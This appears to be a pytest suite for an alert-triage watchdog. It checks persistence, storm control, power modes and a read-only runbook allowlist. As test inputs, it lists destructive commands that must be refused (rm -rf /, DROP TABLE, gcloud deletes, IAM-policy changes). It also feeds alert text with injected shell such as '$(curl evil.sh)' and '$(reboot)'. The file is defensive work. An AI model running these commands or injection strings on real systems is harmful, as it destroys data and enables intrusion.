"""alert_triage (Alert_Triage_P1): persistence/cooldown, storm control, the
read-only runbook allowlist, alert-text-as-data safety, power-mode gating and
the `unknown - no runbook` path. Fixture feeds and injected runners only -
never a real network, subprocess or Slack call."""

from datetime import datetime
from types import SimpleNamespace

import pytest

from agentflow_loop import alert_triage as at
from tests_loop.test_tick import settings

NOW = datetime(2026, 11, 8, 12, 0)


def st(tmp_path, **cfg):
    s = settings(tmp_path)
    s.state_dir.mkdir(parents=True, exist_ok=True)
    s.alert_triage = {"enabled": True, "url": "http://wd", **cfg}
    s.chat = {"slack": {"channel_id": "C1"}}
    return s


def feed(**over):
    rec = {"alert_id": "al-1", "episode_id": "ep-1", "service": "sample-engine",
           "code": "AUDIT:sample_crash_loop", "instance": "host-1",
           "severity": "warn", "state": "open", "count": 3,
           "first_seen": "2026-11-08T10:00:00Z", "last_seen": "2026-11-08T11:00:00Z",
           "message": "42 sources", "slack_ts": "1700.1", "slack_channel": "C1",
           "opens_24h": 1}
    rec.update(over)
    return rec


def book(path, code="sample_crash_loop", diagnose=None, **fm):
    if diagnose is None:
        diagnose = [{"run": "tower", "cmd": ["cat", "/tmp/x"]}]
    lines = ["---", f"code: {code}", "version: 1", "severity: warn",
             "action: diagnose_only", "real_if: |", "  match: /hit/",
             "noise_if: |", "  match: /clear/", "diagnose:"]
    for step in diagnose:
        lines.append(f"  - run: {step['run']}")
        cmd = step["cmd"]
        if isinstance(cmd, str):
            lines.append(f"    cmd: {cmd!r}")
        else:
            lines.append(f"    cmd: [{', '.join(repr(c) for c in cmd)}]")
    lines += ["verify: []", "escalate_after: 1", "---", "prose"]
    p = path / f"{code}.md"
    p.write_text("\n".join(lines), encoding="utf-8")
    return p


def _run_once(s, rows, **kw):
    kw.setdefault("fetch", lambda: (rows, "alerts"))
    kw.setdefault("post", lambda *a, **k: True)
    return at.run(s, NOW, **kw)


# --- WP7: persistence and cooldown ----------------------------------------------


def test_an_alert_must_persist_two_reads_before_diagnosis(tmp_path):
    s = st(tmp_path, persist_reads=2)
    books = {"sample_crash_loop": at.load_runbook(book(tmp_path))}
    out = _run_once(s, [feed()], books=books)
    assert out["diagnosed"] == 0 and out["eligible"] == 0
    out = _run_once(s, [feed()], books=books)
    assert out["diagnosed"] == 1


def test_crit_bypasses_persistence(tmp_path):
    s = st(tmp_path, persist_reads=5)
    books = {"sample_crash_loop": at.load_runbook(book(tmp_path))}
    out = _run_once(s, [feed(severity="page")], books=books)
    assert out["diagnosed"] == 1


def test_cooldown_retriggers_only_on_severity_or_count_change(tmp_path):
    s = st(tmp_path, persist_reads=1, cooldown_minutes=30)
    books = {"sample_crash_loop": at.load_runbook(book(tmp_path))}
    assert _run_once(s, [feed()], books=books)["diagnosed"] == 1
    # Same signature inside the window: skipped.
    assert _run_once(s, [feed()], books=books)["diagnosed"] == 0
    # A count move inside the window: re-triaged.
    assert _run_once(s, [feed(count=9)], books=books)["diagnosed"] == 1


def test_a_cleared_alert_resets_persistence(tmp_path):
    s = st(tmp_path, persist_reads=2)
    books = {"sample_crash_loop": at.load_runbook(book(tmp_path))}
    _run_once(s, [feed()], books=books)
    _run_once(s, [], books=books)                       # it cleared
    assert _run_once(s, [feed()], books=books)["diagnosed"] == 0


# --- WP7: storm control ----------------------------------------------------------


def test_storm_control_caps_diagnoses_and_carries_the_rest(tmp_path):
    s = st(tmp_path, persist_reads=1, per_beat=2)
    books = {"sample_crash_loop": at.load_runbook(book(tmp_path))}
    rows = [feed(alert_id=f"al-{i}", code="AUDIT:sample_crash_loop",
                 first_seen=f"2026-11-08T0{i}:00:00Z") for i in range(4)]
    rows.append(feed(alert_id="al-crit", severity="page",
                     first_seen="2026-11-08T09:00:00Z"))
    out = _run_once(s, rows, books=books)
    assert out["diagnosed"] == 2 and out["eligible"] == 5 and out["carried"] == 3
    # crit leads; longest-open next.
    assert out["findings"][0]["alert"] == "al-crit"


# --- WP7: a runbook with a write command is refused -------------------------------


@pytest.mark.parametrize("cmd", [
    ["rm", "-rf", "/"], ["systemctl", "restart", "x.service"],
    ["psql", "-c", "DELETE FROM harvest_work"],
    ["psql", "-c", "SELECT 1; DROP TABLE x"],
    "journalctl --vacuum-time=1d", ["gsutil", "rm", "gs://b/x"],
    ["gcloud", "compute", "ssh", "host-1", "--command", "rm -rf /"],
    # a read verb as a positional arg does not launder a gcloud write
    ["gcloud", "compute", "instances", "delete", "describe"],
    ["gcloud", "compute", "instances", "delete", "list"],
    ["gcloud", "compute", "instances", "delete", "vm-1"],
    ["gcloud", "projects", "delete", "my-proj"],
    ["gcloud", "compute", "instances", "set", "describe"],
    ["gcloud", "beta", "compute", "ssh", "h", "--command", "id"],
    # hyphenated write verbs and verbs missing from the exact denylist
    # cannot hide behind a trailing read verb (review blocker on PR #1034)
    ["gcloud", "compute", "instances", "delete-access-config", "vm", "list"],
    ["gcloud", "run", "services", "update-traffic", "svc", "list"],
    ["gcloud", "projects", "set-iam-policy", "p", "describe"],
    ["gcloud", "sql", "instances", "failover", "inst", "describe"],
    ["gcloud", "compute", "disks", "resize", "d", "list"],
    ["gcloud", "compute", "instances", "reset-windows-password", "vm",
     "describe"],
    ["gcloud", "functions", "call", "fn", "--region=us-central1"],
    ["gcloud", "projects", "add-iam-policy-binding", "p",
     "--member=user:x", "--role=r"],
    "cat /x | grep y",
])
def test_a_runbook_with_a_write_or_shell_command_is_refused(tmp_path, cmd):
    with pytest.raises(at.RunbookError):
        book(tmp_path, diagnose=[{"run": "tower", "cmd": cmd}]) and \
            at.load_runbook(tmp_path / "sample_crash_loop.md")


def test_an_invalid_runbook_is_skipped_and_the_alert_is_unknown(tmp_path):
    s = st(tmp_path, persist_reads=1)
    book(tmp_path, code="bad", diagnose=[{"run": "tower", "cmd": ["rm", "-rf", "/"]}])
    books = at.load_runbooks(tmp_path)
    assert "bad" not in books
    out = _run_once(s, [feed(code="AUDIT:bad")], books=books)
    assert out["diagnosed"] == 1                     # resolves via runbook_for miss
    assert out["findings"][0]["verdict"] == "unknown - no runbook"


def test_allowlisted_commands_pass(tmp_path):
    p = book(tmp_path, diagnose=[
        {"run": "tower", "cmd": ["cat", "/var/log/x"]},
        {"run": "host-1", "cmd": ["systemctl", "status", "x.service"]},
        {"run": "host-1", "cmd": "journalctl --no-pager -u x -n 50"},
        {"run": "host-1", "cmd": ["psql", "-c", "SELECT count(*) FROM t"]},
        {"run": "gcs", "cmd": ["gcloud", "storage", "ls", "gs://b/"]},
        {"run": "tower", "cmd": ["gcloud", "compute", "instances", "list"]},
        {"run": "tower", "cmd": ["gcloud", "compute", "instances", "describe", "vm-1"]},
        {"run": "tower", "cmd": ["gcloud", "scheduler", "jobs", "describe", "job-1", "--location=us-central1"]},
        {"run": "tower", "cmd": ["gcloud", "logging", "read", "f", "--limit=5"]},
        {"run": "gcs", "cmd": ["gsutil", "cat", "gs://b/x"]},
    ])
    rb = at.load_runbook(p)
    assert len(rb.diagnose) == 10


# --- WP7: alert text is data, never executed --------------------------------------


def test_alert_text_with_shell_metacharacters_is_never_executed(tmp_path):
    s = st(tmp_path, persist_reads=1)
    books = {"sample_crash_loop": at.load_runbook(book(tmp_path))}
    ran = []
    evil = feed(message="x; rm -rf / $(curl evil.sh) `reboot` && echo pwned")
    out = _run_once(s, [evil], books=books,
                    run_cmd=lambda argv, t: ran.append(argv) or {"rc": 0, "out": "hit"})
    assert out["diagnosed"] == 1
    # exactly the runbook's fixed argv ran - nothing from the alert
    assert ran == [["cat", "/tmp/x"]]
    rec = at._load_state(s)["alerts"]["al-1"]
    assert rec["verdict"] == "real"


def test_alert_text_does_not_reach_the_ssh_wrapper(tmp_path):
    s = st(tmp_path, persist_reads=1, ssh_zone="z1")
    rb = book(tmp_path, diagnose=[{"run": "host-1", "cmd": ["ls", "/var"]}])
    books = {"sample_crash_loop": at.load_runbook(rb)}
    ran = []
    evil = feed(message="; reboot", instance="host-1 $(reboot)")
    _run_once(s, [evil], books=books, run_cmd=lambda a, t: ran.append(a) or {"rc": 0})
    assert ran[0][:4] == ["gcloud", "compute", "ssh", "host-1"]
    assert "reboot" not in ran[0]
    assert ran[0][-1] == "ls /var"


# --- WP7: power modes --------------------------------------------------------------


def test_paused_runs_nothing_and_low_caps_at_one(tmp_path):
    s = st(tmp_path, persist_reads=1)
    from agentflow_loop import power as pw
    pw.set_mode(s, "paused", set_by="t", now=NOW)
    books = {"sample_crash_loop": at.load_runbook(book(tmp_path))}
    out = _run_once(s, [feed()], books=books)
    assert out["skipped"] == "power paused" and "diagnosed" not in out
    pw.set_mode(s, "low", set_by="t", now=NOW)
    rows = [feed(alert_id=f"al-{i}") for i in range(3)]
    out = _run_once(s, rows, books=books)
    assert out["diagnosed"] == 1


def test_adaptive_low_caps_like_low(tmp_path):
    s = st(tmp_path, persist_reads=1)
    s.power = {"adaptive_enter_s": 0}
    from agentflow_loop import power as pw
    pw.set_mode(s, "adaptive", set_by="t", now=NOW)
    pw.adaptive_step(s, {}, 0.5, 20.0, NOW)
    assert pw.effective_mode(s, NOW) == "low"
    books = {"sample_crash_loop": at.load_runbook(book(tmp_path))}
    rows = [feed(alert_id=f"al-{i}") for i in range(3)]
    out = _run_once(s, rows, books=books)
    assert out["diagnosed"] == 1


# --- WP7: unknown code --------------------------------------------------------------


def test_unknown_code_gives_unknown_no_runbook_and_a_gap(tmp_path):
    s = st(tmp_path, persist_reads=1)
    out = _run_once(s, [feed(code="AUDIT:never_seen")], books={})
    assert out["findings"][0]["verdict"] == "unknown - no runbook"
    assert "AUDIT:never_seen" in out["runbook_gaps"]
    m = at._load_state(s)["metrics"]
    assert m["diagnosed"] == 1 and m["unknown"] == 1


def test_runbook_lookup_order(tmp_path):
    books = {"x": SimpleNamespace(), "svc-a": SimpleNamespace(), "inst-1": SimpleNamespace()}
    pick = lambda a: at.runbook_for(books, a)
    a = at.Alert("k", "AUDIT:x", "svc", "i", "warn")
    assert pick(a) is books["x"]                       # AUDIT:<check> first
    a = at.Alert("k", "EVENT", "svc-a", "inst-1", "warn")
    assert pick(a) is books["inst-1"]                  # feed instance next
    a = at.Alert("k", "STALE", "svc-a", "", "warn")
    assert pick(a) is books["svc-a"]                   # service-scoped last but one


# --- the outputs --------------------------------------------------------------------


def test_a_diagnosis_writes_jsonl_post_and_state(tmp_path):
    s = st(tmp_path, persist_reads=1)
    posts = []
    books = {"sample_crash_loop": at.load_runbook(book(tmp_path))}
    out = _run_once(s, [feed()], books=books,
                    run_cmd=lambda a, t: {"rc": 0, "out": "hit"},
                    post=lambda *a: posts.append(a) or True)
    assert out["diagnosed"] == 1
    lines = (s.state_dir / at.LOG_FILE).read_text(encoding="utf-8").splitlines()
    # The diagnosis row, then P3's `opened` episode event on the same ledger.
    assert len(lines) == 2
    import json
    rec = json.loads(lines[0])
    assert rec["verdict"] == "real" and rec["runbook"].startswith("sample_crash_loop.md")
    assert posts and posts[0][1] == "C1"               # threaded on the alert's channel
    assert posts[0][2] == "1700.1"                     # thread_ts = slack_ts


def test_no_thread_anchor_means_local_only(tmp_path):
    s = st(tmp_path, persist_reads=1)
    posts = []
    out = _run_once(s, [feed(slack_ts="")], books={},
                    post=lambda *a: posts.append(a) or True)
    assert posts == []                                  # thread-or-nothing
    assert out["findings"][0]["slack"] == "no thread anchor"


def test_a_timeout_is_diagnosis_timed_out_not_a_retry(tmp_path):
    s = st(tmp_path, persist_reads=1)
    books = {"sample_crash_loop": at.load_runbook(book(tmp_path))}
    out = _run_once(s, [feed()], books=books,
                    run_cmd=lambda a, t: {"rc": -1, "timed_out": True})
    assert out["findings"][0]["verdict"] == "diagnosis timed out"


def test_doctor_line_reports_counters_and_gaps(tmp_path):
    s = st(tmp_path, persist_reads=1)
    _run_once(s, [feed(code="AUDIT:never_seen")], books={})
    ok, line = at.doctor_line(s)
    assert ok and "alert triage:" in line and "never_seen" in line


def test_disabled_and_unconfigured_are_quiet(tmp_path):
    s = st(tmp_path, enabled=False)
    assert _run_once(s, [feed()])["skipped"] == "disabled"
    s = st(tmp_path)
    s.alert_triage = {"enabled": True}                  # no url, no token
    out = at.run(s, NOW)
    assert out["skipped"] == "no watchdog"
